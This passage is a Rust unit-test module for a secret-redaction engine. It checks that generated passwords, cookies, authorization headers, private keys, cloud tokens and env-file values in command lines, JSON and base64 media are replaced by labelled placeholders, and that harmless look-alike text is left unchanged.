            "the login and password fields are required",
            "passwordLabel: \"Your password here\"",
            "{\"auth\": \"required\", \"oauth\": \"enabled\"}",
        ] {
            becomes(&r, text, text);
        }
    }

    /// A transcript pairs a call with its result by these.
    #[test]
    fn ids_of_calls_stay() {
        let r = rules();
        for seed in 200..260 {
            let id = made(seed, 22, ALNUM);
            for name in ["toolu_bdrk_01", "srvtoolu_vrtx_01", "msg_bdrk_01", "req_vrtx_01", "toolu_01"] {
                let text = format!("{name}{id}");
                becomes(&r, &text, &text);
            }
        }
        let long = format!("toolu_bdrk_01{}", made(261, 40, ALNUM));
        assert!(!r.text(&long).contains(&long));
    }

    #[test]
    fn passwords_on_a_command_line() {
        let r = rules();
        let pw = &made(20, 7, LOWER);
        for (before, after) in [
            ("curl -u admin:", " https://x.example/a"),
            ("curl -sSu 'admin:", "' https://x.example/a"),
            ("cd /tmp && curl https://x.example/a --user \"admin:", "\""),
            ("{\"command\":\"curl -u \\\"admin:", "\\\" https://x.example/a\"}"),
            ("mysql -h db -uroot -p", " app"),
            ("/usr/bin/mysqldump -p'", "' app > dump.sql"),
            ("sshpass -p ", " ssh -p 2222 u@h"),
            ("sshpass -p '", "' ssh -p 2222 u@h"),
            ("redis-cli -h cache -a ", " ping"),
            ("docker login -u me -p ", " registry.example"),
        ] {
            becomes(&r, &format!("{before}{pw}{after}"), &format!("{before}[REDACTED:command_password]{after}"));
        }
        // An argument in quotes is taken to its quote, blanks and all.
        becomes(&r, &format!("curl -u \"me:{pw} and more\" https://x.example"), "curl -u \"me:[REDACTED:command_password]\" https://x.example");
        for text in [
            "mysql -u root -p app",
            "mysql -u root -p < dump.sql; mkdir -p /srv/data",
            "docker run --name mysql -p 3306:3306 -p8080:80 mysql:8",
            "docker compose -p project up",
            "cc -I/usr/include/mysql -pthread -o a a.c -lmysqlclient -pedantic",
            "curl -sS -o out.json https://x.example/a:b",
            "ssh -p 2222 u@h 'ls -a'",
        ] {
            becomes(&r, text, text);
        }
    }

    #[test]
    fn headers() {
        let r = rules();
        let (a, b) = (&made(30, 12, LOWER), &made(31, 9, LOWER));
        becomes(&r, &format!("Cookie: theme=dark; sid={a}; csrf={b}"), "Cookie: theme=dark; sid=[REDACTED:cookie]; csrf=[REDACTED:cookie]");
        becomes(&r, &format!("-H 'cookie: sid={a}' -v"), "-H 'cookie: sid=[REDACTED:cookie]' -v");
        becomes(
            &r,
            &format!("< Set-Cookie: sid={a}; Path=/some/long/path; Domain=.shop.example; Max-Age=31536000; HttpOnly"),
            "< Set-Cookie: sid=[REDACTED:cookie]; Path=/some/long/path; Domain=.shop.example; Max-Age=31536000; HttpOnly",
        );
        becomes(&r, &format!("Authorization: ApiKey {a}12345678"), "Authorization: ApiKey [REDACTED:authorization]");
        becomes(&r, &format!("{{\"Authorization\": \"{a}12345678\"}}"), "{\"Authorization\": \"[REDACTED:authorization]\"}");
        for text in ["Authorization: Bearer <token>", "The Cookie: a small file", "authorization: none", "cookie: consent=yes"] {
            becomes(&r, text, text);
        }
    }

    #[test]
    fn names_of_passwords() {
        let r = rules();
        let pw = &made(40, 9, LOWER);
        let hidden = |name: &str| format!("[REDACTED:{name}]");
        for (before, after, name) in [
            ("passphrase=", "", "secret_assignment"),
            ("{\"passphrase\": \"", "\"}", "secret_assignment"),
            ("gpg --batch --passphrase ", " --decrypt a.gpg", "secret_flag"),
            ("DB_PASS=", "", "secret_assignment"),
            ("export MYSQL_PWD=", "", "secret_assignment"),
            ("  pass: \"", "\",", "secret_assignment"),
            ("'password' => '", "',", "secret_assignment"),
            ("DB_PASSWORD\\u003d", "", "secret_assignment"),
            ("postgres:\\/\\/admin:", "@db\\/app", "url_password"),
        ] {
            becomes(&r, &format!("{before}{pw}{after}"), &format!("{before}{}{after}", hidden(name)));
        }
        for text in [
            "PWD=/home/dev/project",
            "OLDPWD=/tmp/somewhere",
            "{\"PWD\":\"/home/dev/project\"}",
            "--- PASS: TestRedactorKeepsText (0.00s)",
            "first_pass = parse(tokens_in)",
            "tokens => tokens.filter(Boolean)",
            "proxy_pass http://upstream_app;",
        ] {
            becomes(&r, text, text);
        }
    }

    #[test]
    fn strings_under_a_secret_name() {
        let r = rules();
        let hidden = "[REDACTED:secret_assignment]";
        let pw = made(50, 9, LOWER);
        assert_eq!(
            r.json(json!({ "password": [pw], "secrets": { "db": pw, "port": 5432, "on": "true", "deep": [{ "x": pw }] }, "cookie": pw, "pwd": "/home/dev/x", "path": pw })),
            json!({ "password": [hidden], "secrets": { "db": hidden, "port": 5432, "on": "true", "deep": [{ "x": hidden }] }, "cookie": hidden, "pwd": "/home/dev/x", "path": pw })
        );
        // Only what the provider encrypted is kept, which is a string.
        let token = format!("ghp_{}", made(51, 36, ALNUM));
        assert_eq!(r.json(json!({ "encrypted_content": { "x": token } })), json!({ "encrypted_content": { "x": "[REDACTED:github_token]" } }));
        assert_eq!(r.json(json!({ "encrypted_content": token })), json!({ "encrypted_content": token }));
    }

    /// Standard base64 is one token, wherever its `+` and `/` are, and a path is none.
    #[test]
    fn base64_is_redacted_whole() {
        let r = rules();
        let (mut whole, mut readable) = (0, 0);
        for seed in 100..400 {
            let token = format!("{}=", made(seed, 43, BASE64));
            let out = r.text(&format!("value {token} end"));
            whole += usize::from(out == "value [REDACTED:high_entropy] end");
            readable += usize::from(out.contains(&token));
        }
        assert!(whole >= 270 && readable <= 6, "{whole} of 300 whole, {readable} readable");
        for text in [
            "src/components/Button/ButtonGroup/index",
            "https://docs.example/en-US/docs/Web/API/WebGL2RenderingContext/beginTransformFeedback",
            "/data/projects/Exp2024Q3/RunA7x9/modelV2b/ckpt12k/train.py",
            "node_modules/@types/node/v22/fs/promises/index.d.ts",
        ] {
            becomes(&r, text, text);
        }
    }

    /// In a string of JSON kept as text a line break is `\n`, and a token right after it is still one.
    #[test]
    fn after_a_written_out_line_break() {
        let r = rules();
        let key = format!("AKIA{}", made(60, 16, &ALNUM[..26]));
        becomes(&r, &format!("total 7\\n{key}\\tActive\\n"), "total 7\\n[REDACTED:aws_key]\\tActive\\n");
        let out = json!({ "output": format!("a\n{}\n", made(61, 40, ALNUM)) }).to_string();
        assert_eq!(serde_json::from_str::<Value>(&r.text(&out)).unwrap()["output"], "a\n[REDACTED:high_entropy]\n");
    }

    /// A known value inside a longer secret must not take away what the longer one goes by.
    #[test]
    fn rules_read_the_text_as_written() {
        let mut r = rules();
        r.add_literal("postgres", "DB_USER");
        let pw = made(70, 12, LOWER);
        let out = r.text(&format!("postgres://app:{pw}@db/app"));
        assert!(!out.contains(&pw), "{out}");
        r.add_literal("two words", "A_PASS");
        becomes(&r, "password=\"two words\"", "password=\"[REDACTED:env_value]\"");
    }

    #[test]
    fn private_keys() {
        let r = rules();
        let line = |i| made(i, 64, BASE64);
        let body = format!("{}\n{}\n{}", line(80), line(81), &line(82)[..20]);
        let mark = |edge: &str, kind: &str| format!("-----{edge} {kind}-----");
        for kind in ["PRIVATE KEY", "RSA PRIVATE KEY", "PGP PRIVATE KEY BLOCK"] {
            let (begin, end) = (mark("BEGIN", kind), mark("END", kind));
            becomes(&r, &format!("a {begin}\n{body}\n{end} b"), "a [REDACTED:private_key] b");
            // Cut short, as `head` leaves it, with headers and with its line breaks written out.
            becomes(&r, &format!("a {begin}\nVersion: 1\n\n{body} b"), "a [REDACTED:private_key] b");
            becomes(&r, &format!("a {begin}\\n{} b", body.replace('\n', "\\n")), "a [REDACTED:private_key] b");
        }
        let public = mark("BEGIN", "PUBLIC KEY");
        becomes(&r, &public, &public);
        // Many beginnings and no end cost what the text is long, not that times their number.
        let many = format!("{}\n{}\n", mark("BEGIN", "RSA PRIVATE KEY"), &line(83)[..20]).repeat(40_000);
        let start = std::time::Instant::now();
        assert!(!r.text(&many).contains(&line(83)[..20]));
        assert!(start.elapsed().as_secs() < 20);
    }

    #[test]
    fn media() {
        let r = rules();
        let pw = made(90, 9, LOWER);
        let block = |ty: &str, data: &str| json!({ "type": "base64", "media_type": ty, "data": data });
        let text = to_base64(format!("DB_PASSWORD={pw}\nüber\n").as_bytes());
        let Value::String(clean) = r.json(block("text/plain", &text))["data"].take() else { panic!() };
        assert_eq!(String::from_utf8(unbase64(&clean, usize::MAX).unwrap()).unwrap(), "DB_PASSWORD=[REDACTED:secret_assignment]\nüber\n");
        for kept in [block("text/plain", &to_base64(b"nothing here")), block("image/png", &to_base64(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR password=abcdefghi"))] {
            assert_eq!(r.json(kept.clone()), kept);
        }
        assert_eq!(r.json(block("text/plain", &format!("password={pw}"))), block("text/plain", "password=[REDACTED:secret_assignment]"));
        for n in 0..70 {
            let bytes: Vec<u8> = (0..n).map(|i| (i * 37) as u8).collect();
            assert_eq!(unbase64(&to_base64(&bytes), usize::MAX), Some(bytes));
        }
    }

    #[test]
    fn env_files_in_any_encoding() {
        let value = "geheim-für-alle";
        let line = format!("API_TOKEN={value}\r\n");
        let utf16: Vec<u8> = [0xfeff].into_iter().chain(line.encode_utf16()).flat_map(u16::to_le_bytes).collect();
        let latin1: Vec<u8> = line.chars().map(|c| c as u8).collect();
        for bytes in [line.clone().into_bytes(), utf16, latin1] {
            let mut r = rules();
            env_texts(bytes).iter().for_each(|t| r.add_env_file(t, "app"));
            becomes(&r, &format!("it is {value}."), "it is [REDACTED:env_value].");
        }
        assert!(!env_texts(vec![0x85, 0x01, 0xff, 0xfe, 0x00, 0x41]).is_empty());
    }

    #[test]
    fn the_folders_own_name_is_no_secret() {
        let with = |env: &str| {
            let mut r = rules();
            r.add_env_file(env, "acme-router");
            r
        };
        for env in ["APP_NAME=Acme-Router", "APP_NAME=\"Acme-Router\"", "APP_NAME=Acme-Router # shown to users"] {
            becomes(&with(env), "Acme-Router launch review", "Acme-Router launch review");
        }
        // A secret with that value is still one, wherever else it stands, and so is a value that only holds the name.
        let env = "APP_NAME=acme-router\nDB_PASSWORD=acme-router\nHOST=acme-router.internal\n";
        becomes(&with(env), "acme-router at acme-router.internal", "[REDACTED:env_value] at [REDACTED:env_value]");
        becomes(&with("APP_NAME=another-app"), "another-app", "[REDACTED:env_value]");
    }

    #[test]
    fn protected_folders() {
        let p = |d: &str| protected_root(d, "/Users/me", true);
        assert_eq!(p("/Users/me/Documents/GitHub/app").as_deref(), Some("/Users/me/Documents"));
        assert_eq!(p("/Users/me/Documents").as_deref(), Some("/Users/me/Documents"));
        assert_eq!(p("/Users/me/Library/Mobile Documents/x").as_deref(), Some("/Users/me/Library/Mobile Documents"));
        assert_eq!(p("/Volumes/Backup/code").as_deref(), Some("/Volumes/Backup"));
        assert_eq!(p("/Users/me/DocumentsOld/x"), None);
        assert_eq!(p("/Users/me/code/app"), None);
        assert_eq!(protected_root("/Users/me/Documents/x", "/Users/me", false), None);
    }

    /// A listing that never answers gives up instead of holding up the upload.
    #[test]
    fn listing_gives_up() {
        let slow = list_within(|| std::thread::sleep(std::time::Duration::from_secs(5)), std::time::Duration::from_millis(50));
        assert!(slow.is_none());
        assert_eq!(list_within(|| 7, std::time::Duration::from_secs(5)), Some(7));
    }
}
